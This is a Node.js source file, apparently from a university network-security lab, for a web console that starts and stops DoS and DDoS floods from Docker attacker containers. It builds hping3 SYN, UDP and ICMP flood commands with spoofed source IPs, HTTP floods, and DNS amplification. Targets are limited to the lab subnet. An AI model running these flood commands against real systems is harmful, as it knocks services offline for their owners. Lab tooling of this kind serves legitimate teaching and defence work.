#!/usr/bin/env node
/**
 * Standalone Traffic Generator Console (Attacker Web Controller)
 * DUT PBL3 · Network Security Lab
 *
 * Bam nut phat 7 kich ban (giong run_demo) tu container attacker trong lab Docker.
 * Moi kich ban chay o 1 trong 2 cuong do: paced (dieu tiet pps) hoac max (line-rate).
 */
const http = require("http");
const path = require("path");
const fs = require("fs");
const { spawn, exec, execFile } = require("child_process");

// Resolve express & ws from local or ../dashboard/node_modules
function loadDep(name) {
  try {
    return require(name);
  } catch (e) {
    const fallbackPath = path.join(__dirname, "..", "dashboard", "node_modules", name);
    if (fs.existsSync(fallbackPath)) {
      return require(fallbackPath);
    }
    throw new Error(`Cannot find module '${name}'. Run npm install in dashboard/ or attacker_dashboard/.`);
  }
}

const express = loadDep("express");
const { WebSocketServer } = loadDep("ws");

// Parse CLI flags
const args = process.argv.slice(2);
function getArg(flag, fallback) {
  const idx = args.indexOf(flag);
  if (idx >= 0 && idx + 1 < args.length) return args[idx + 1];
  return fallback;
}

const PORT = parseInt(getArg("--port", process.env.PORT || "4000"), 10);
// Mac dinh chi nghe tren localhost: trang nay DIEU KHIEN tan cong nen khong mo ra LAN.
const HOST = getArg("--host", process.env.HOST || "127.0.0.1");

// ===== Lab Docker: phat tai TU container attacker (khong con sudo tren host) =====
const VICTIM = getArg("--victim", process.env.VICTIM || "172.30.0.10");
const ATTACKER = getArg("--attacker", process.env.ATTACKER || "attacker1"); // container phat tai 1 nguon (DoS)
const ATTACKER_CONTAINERS = ["attacker1", "attacker2", "attacker3", "attacker4", "attacker5", "attacker6"];
const LAB_SUBNET = /^172\.30\.0\.\d{1,3}$/;  // chi cho phep target/reflector trong mang lab

// Chi cho phep IP trong mang lab: chong tro tan cong ra IP ngoai VA chong chen tham so '-...'
function validLabIp(ip) { return typeof ip === "string" && LAB_SUBNET.test(ip.trim()); }
function clampPps(v) { const n = parseInt(v, 10); return Number.isFinite(n) ? Math.min(5000, Math.max(10, n)) : 200; }
function clampPort(v) { const n = parseInt(v, 10); return Number.isFinite(n) && n > 0 && n < 65536 ? n : 80; }

// ===== 7 kich ban (khop voi run_demo) =====
// nsrc: so container phat (1 = DoS, 6 = DDoS). proto quyet dinh cong cu + cach kiem moi truong.
const SCENARIOS = {
  SYN_DOS:   { layer: "L4 Transport", vector: "TCP SYN", nsrc: 1, spoof: false, proto: "hping3" },
  SYN_DDOS:  { layer: "L4 Transport", vector: "TCP SYN", nsrc: 6, spoof: true,  proto: "hping3" },
  UDP_DOS:   { layer: "L4 Transport", vector: "UDP",     nsrc: 1, spoof: false, proto: "hping3" },
  UDP_DDOS:  { layer: "L4 Transport", vector: "UDP",     nsrc: 6, spoof: true,  proto: "hping3" },
  ICMP_DDOS: { layer: "L3 Network",   vector: "ICMP",    nsrc: 6, spoof: true,  proto: "hping3" },
  HTTP_DDOS: { layer: "L7 Application", vector: "HTTP",  nsrc: 6, spoof: false, proto: "http" },
  DNS:       { layer: "Reflection",   vector: "DNS amp", nsrc: 1, spoof: false, proto: "dns" },
};

// Dung lenh phat tai cho 1 container (inner la phan sau "docker exec <ten>").
function buildInner(code, intensity, p) {
  const flood = intensity === "max";
  const pace = flood ? ["--flood"] : ["-i", `u${p.us}`];
  switch (code) {
    case "SYN_DOS":   return ["hping3", "-S", "-p", String(p.port), "-q", ...pace, p.target];
    case "SYN_DDOS":  return ["hping3", "-S", "-p", String(p.port), "-q", "--rand-source", ...pace, p.target];
    case "UDP_DOS":   return ["hping3", "--udp", "-p", String(p.port), "-q", ...pace, p.target];
    case "UDP_DDOS":  return ["hping3", "--udp", "-p", String(p.port), "-q", "--rand-source", ...pace, p.target];
    case "ICMP_DDOS": return ["hping3", "--icmp", "-q", "--rand-source", ...pace, p.target];
    case "HTTP_DDOS":
      return flood
        ? ["ab", "-k", "-c", "100", "-t", "99999", "-n", "100000000", `http://${p.target}:${p.port}/`]
        : ["python3", "/app/http_flood.py", p.target, "-p", String(p.port), "-t", "20", "--pps", String(p.pps), "-d", "999999"];
    case "DNS":
      return ["python3", "/app/dns_amp.py", p.reflector, "--victim", p.target, "--pps", flood ? "0" : String(p.pps)];
    default:
      return null;
  }
}

function describe(code, intensity) {
  const sc = SCENARIOS[code];
  const src = sc.nsrc === 6 ? "6 nguon" : "1 nguon";
  const lv = intensity === "max" ? "line-rate" : "paced";
  const spoof = sc.spoof ? ", gia mao IP" : "";
  return `${sc.vector} ${sc.layer} - ${src}${spoof} (${lv})`;
}

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

let activeScenario = null; // { name, desc, intensity, nsrc, target, port, reflector, pps, startTime }
let currentProcs = [];     // cac tien trinh docker exec dang chay (1 hoac 6 container)
let eventLogs = [];
let wss = null;

function addLog(level, msg) {
  const item = {
    id: Date.now() + "_" + Math.random().toString(36).substr(2, 4),
    time: new Date().toLocaleTimeString(),
    level, // 'info', 'warn', 'err', 'success'
    msg,
  };
  eventLogs.push(item);
  if (eventLogs.length > 200) eventLogs.shift();
  broadcast({ type: "log", data: item });
}

function broadcast(obj) {
  if (!wss || !wss.clients) return;
  const raw = JSON.stringify(obj);
  wss.clients.forEach((c) => {
    if (c.readyState === 1) c.send(raw);
  });
}

function broadcastStatus() {
  broadcast({ type: "status", data: { active: !!activeScenario, scenario: activeScenario } });
}

// Kill running attack processes & background tools
function stopCurrentAttack() {
  return new Promise((resolve) => {
    const procs = currentProcs;   // chup bien cuc bo -> timer khong giet nham tien trinh MOI
    currentProcs = [];
    for (const proc of procs) {
      try {
        proc.kill("SIGINT");
        setTimeout(() => { try { proc.kill("SIGKILL"); } catch (e) {} }, 500);
      } catch (e) {}
    }
    // Dung moi cong cu tan cong BEN TRONG cac container attacker (ten container co dinh -> an toan)
    const killIn = ATTACKER_CONTAINERS
      .map((c) => `docker exec ${c} sh -c "pkill -f 'hping3|http_flood.py|dns_amp.py|ab -k' 2>/dev/null; true"`)
      .join("; ");
    exec(killIn + "; true", () => {
      if (activeScenario) {
        addLog("warn", `[DUNG] Da ngat kich ban ${activeScenario.name} (${activeScenario.desc}). He thong ve IDLE.`);
      }
      activeScenario = null;
      broadcastStatus();
      resolve();
    });
  });
}

// -------------------------------------------------------------
// Environment Check Helpers
// -------------------------------------------------------------
// Kiem tra cong cu BEN TRONG container attacker (ten cong cu la hang so trong code -> an toan)
function checkBinary(name) {
  return new Promise((resolve) => {
    execFile("docker", ["exec", ATTACKER, "sh", "-c", `command -v ${name}`], (err, stdout) => {
      resolve(!err && !!(stdout || "").trim());
    });
  });
}

function checkPythonModule(mod) {
  return new Promise((resolve) => {
    execFile("docker", ["exec", ATTACKER, "python3", "-c", `import ${mod}`], (err) => resolve(!err));
  });
}

async function performEnvironmentCheck(logToWeb = true) {
  // Container attacker chua chay / docker loi?
  const up = await new Promise((r) => execFile("docker", ["inspect", "-f", "{{.State.Running}}", ATTACKER], (e, o) => r(!e && (o || "").trim() === "true")));
  if (!up) {
    if (logToWeb) {
      addLog("err", `[MOI TRUONG] Khong thay container '${ATTACKER}' dang chay.`);
      addLog("info", "Khoi dong lab: docker compose up -d --build");
    }
    return { ok: false, missing: ["container"], installCmd: "docker compose up -d --build" };
  }
  const missing = [];
  if (!(await checkBinary("hping3"))) missing.push("hping3");
  if (!(await checkBinary("ab"))) missing.push("ab");
  if (!(await checkBinary("python3"))) missing.push("python3");
  if (!(await checkPythonModule("scapy"))) missing.push("scapy");

  if (missing.length === 0) {
    if (logToWeb) addLog("success", `[MOI TRUONG SAN SANG] Container ${ATTACKER} da co hping3, ab, python3, scapy. Phat duoc ca 7 kich ban vao ${VICTIM}.`);
    return { ok: true, missing: [] };
  }
  if (logToWeb) {
    addLog("warn", `[KIEM TRA] Container ${ATTACKER} con thieu: ${missing.join(", ")}.`);
    addLog("info", "Dung lai image lab: docker compose up -d --build");
  }
  return { ok: false, missing, installCmd: "docker compose up -d --build" };
}

// 1. Pre-flight Target Check (Ping + HTTP Probe)
app.post("/api/check", (req, res) => {
  const target = (req.body.target || "").trim();
  const port = clampPort(req.body.port);

  if (!validLabIp(target)) {
    return res.status(400).json({ ok: false, error: "Target phai la IP trong mang lab 172.30.0.0/24 (vd 172.30.0.10)" });
  }

  // Buoc 1: Do kha nang ket noi TU container attacker bang hping3 ICMP (image khong co 'ping').
  // execFile (khong qua shell) + target da kiem -> khong the chen lenh.
  execFile("docker", ["exec", ATTACKER, "hping3", "--icmp", "-c", "1", target], { timeout: 3000 }, (pingErr, pingStdout, pingStderr) => {
    const out = (pingStdout || "") + (pingStderr || "");
    const recv = out.match(/(\d+)\s+packets received/);
    const pingOk = recv ? parseInt(recv[1], 10) > 0 : !pingErr;
    let pingMs = null;
    const m = out.match(/rtt=([0-9.]+)/);
    if (m) pingMs = parseFloat(m[1]);

    // Buoc 2: Thu HTTP GET toi may chu Web Victim
    const t0 = Date.now();
    const probeReq = http.get(
      { host: target, port: port, path: "/", timeout: 2000 },
      (probeRes) => {
        const httpMs = Date.now() - t0;
        probeRes.resume();
        const httpOk = probeRes.statusCode >= 200 && probeRes.statusCode < 500;
        addLog(
          httpOk ? "success" : "warn",
          `[Check Target] ${target}:${port} -- Ping: ${pingOk ? pingMs + "ms" : "ERR"} | HTTP ${probeRes.statusCode} (${httpMs}ms)`
        );
        res.json({
          ok: true, target, port,
          ping: { ok: pingOk, ms: pingMs },
          http: { ok: httpOk, code: probeRes.statusCode, ms: httpMs },
        });
      }
    );

    probeReq.on("error", (err) => {
      const httpMs = Date.now() - t0;
      addLog("warn", `[Check Target] ${target}:${port} -- Ping: ${pingOk ? pingMs + "ms" : "ERR"} | HTTP Loi: ${err.message}`);
      res.json({
        ok: true, target, port,
        ping: { ok: pingOk, ms: pingMs },
        http: { ok: false, code: null, ms: httpMs, error: err.message },
      });
    });

    probeReq.on("timeout", () => {
      probeReq.destroy();
      res.json({
        ok: true, target, port,
        ping: { ok: pingOk, ms: pingMs },
        http: { ok: false, code: null, ms: 2000, error: "HTTP Timeout (2s)" },
      });
    });
  });
});

// 2. Start Test Scenario
app.post("/api/attack/start", async (req, res) => {
  const scenario = req.body.scenario;
  const intensity = req.body.intensity === "paced" ? "paced" : "max";
  const target = (req.body.target || VICTIM).trim();
  const port = clampPort(req.body.port);
  const reflector = (req.body.reflector || "172.30.0.30").trim();
  const pps = clampPps(req.body.pps);

  const SC = SCENARIOS[scenario];
  if (!SC) return res.status(400).json({ ok: false, error: `Kich ban khong hop le: ${scenario}` });

  // Khoa muc tieu trong mang lab -> khong the tro tan cong ra IP ngoai (an toan + dung Docker-only)
  if (!validLabIp(target)) {
    return res.status(400).json({ ok: false, error: `Target "${target}" ngoai mang lab 172.30.0.0/24. Chi tan cong victim ${VICTIM} cua lab.` });
  }
  if (scenario === "DNS" && !validLabIp(reflector)) {
    return res.status(400).json({ ok: false, error: `Reflector "${reflector}" ngoai mang lab 172.30.0.0/24.` });
  }

  // Kiem tra container attacker co du cong cu (tools nam san trong image)
  if (SC.proto === "hping3" && !(await checkBinary("hping3"))) {
    addLog("err", `Container ${ATTACKER} chua co 'hping3'. Dung lai lab: docker compose up -d --build`);
    return res.status(400).json({ ok: false, error: `Container ${ATTACKER} thieu hping3 (docker compose up -d --build)` });
  }
  if (SC.proto === "http") {
    if (intensity === "max" && !(await checkBinary("ab"))) {
      addLog("err", `Container ${ATTACKER} chua co 'ab' (apache2-utils) cho HTTP max.`);
      return res.status(400).json({ ok: false, error: `Container ${ATTACKER} thieu ab (docker compose up -d --build)` });
    }
    if (intensity === "paced" && !(await checkBinary("python3"))) {
      return res.status(400).json({ ok: false, error: `Container ${ATTACKER} thieu python3` });
    }
  }
  if (SC.proto === "dns") {
    if (!(await checkBinary("python3"))) return res.status(400).json({ ok: false, error: `Container ${ATTACKER} thieu python3` });
    if (!(await checkPythonModule("scapy"))) return res.status(400).json({ ok: false, error: `Container ${ATTACKER} thieu scapy` });
  }

  await stopCurrentAttack();

  const us = Math.max(10, Math.floor(1000000 / pps));
  const inner = buildInner(scenario, intensity, { target, port, pps, reflector, us });
  if (!inner) return res.status(400).json({ ok: false, error: `Khong dung duoc lenh cho ${scenario}` });

  const containers = SC.nsrc === 6 ? ATTACKER_CONTAINERS : [ATTACKER];
  const desc = describe(scenario, intensity);

  if (SC.spoof && intensity === "max") {
    addLog("warn", `[LUU Y] ${scenario} gia mao IP o muc Max: chi ban khi host da ngat Internet (goi tra loi toi IP gia co the lot ra ngoai).`);
  }
  addLog("info", `[KICH HOAT] ${scenario} - ${desc} -> ${containers.join(", ")} => ${target}:${port}${intensity === "paced" ? ` (pps=${pps})` : ""}`);

  try {
    const procs = [];
    let remaining = containers.length;
    for (const c of containers) {
      const cmd = ["docker", "exec", c, ...inner];
      const proc = spawn(cmd[0], cmd.slice(1), { detached: false, stdio: ["ignore", "pipe", "pipe"] });

      proc.stdout.on("data", (data) => {
        const line = data.toString().trim();
        if (line) addLog("info", `[${scenario}/${c}] ${line}`);
      });
      proc.stderr.on("data", (data) => {
        const line = data.toString().trim();
        if (line) addLog("warn", `[${scenario}/${c}] ${line}`);
      });
      proc.on("exit", (code) => {
        remaining -= 1;
        if (remaining <= 0 && activeScenario && activeScenario.name === scenario) {
          addLog("info", `[${scenario}] Tat ca tien trinh phat tai da ket thuc.`);
          activeScenario = null;
          currentProcs = [];
          broadcastStatus();
        }
      });
      procs.push(proc);
    }

    currentProcs = procs;
    activeScenario = {
      name: scenario,
      desc,
      intensity,
      nsrc: SC.nsrc,
      target, port, reflector, pps,
      cmdStr: `docker exec <${SC.nsrc === 6 ? "6 attacker" : ATTACKER}> ${inner.join(" ")}`,
      startTime: Date.now(),
    };

    broadcastStatus();
    res.json({ ok: true, active: true, scenario: activeScenario });
  } catch (err) {
    addLog("err", `[LOI] Khong the spawn lenh: ${err.message}`);
    res.status(500).json({ ok: false, error: err.message });
  }
});

// 3. Stop Attack
app.post("/api/attack/stop", async (req, res) => {
  await stopCurrentAttack();
  res.json({ ok: true, active: false });
});

// 4. Status API
app.get("/api/status", (req, res) => {
  res.json({ active: !!activeScenario, scenario: activeScenario, logs: eventLogs.slice(-50) });
});

// 5. Environment Check API
app.get("/api/env-check", async (req, res) => {
  const result = await performEnvironmentCheck(false);
  res.json(result);
});

const server = http.createServer(app);
wss = new WebSocketServer({ server });

wss.on("connection", (ws) => {
  ws.send(JSON.stringify({
    type: "init",
    data: { active: !!activeScenario, scenario: activeScenario, logs: eventLogs.slice(-50) },
  }));
});

server.listen(PORT, HOST, () => {
  console.log(`=======================================================`);
  console.log(`  Traffic Generator Console (DUT PBL3 Attacker Controller)`);
  console.log(`  Web Console: http://${HOST === "0.0.0.0" ? "localhost" : HOST}:${PORT}`);
  console.log(`  Emergency stop: Ctrl+C or Click 'Dung tat ca' in Browser`);
  console.log(`=======================================================`);
  addLog("info", `Bang dieu khien da khoi dong tai cong ${PORT}. San sang phat tai (victim lab: ${VICTIM}).`);
  // Tu dong kiem tra cong cu khi khoi dong va thong bao len giao dien
  performEnvironmentCheck(true);
});

// Dam bao dung moi tan cong trong container khi dong server (Ctrl+C / kill)
let shuttingDown = false;
function gracefulExit() {
  if (shuttingDown) return;
  shuttingDown = true;
  stopCurrentAttack().finally(() => process.exit(0));
  setTimeout(() => process.exit(0), 2000); // chot cung neu docker exec treo
}
process.on("SIGINT", gracefulExit);
process.on("SIGTERM", gracefulExit);
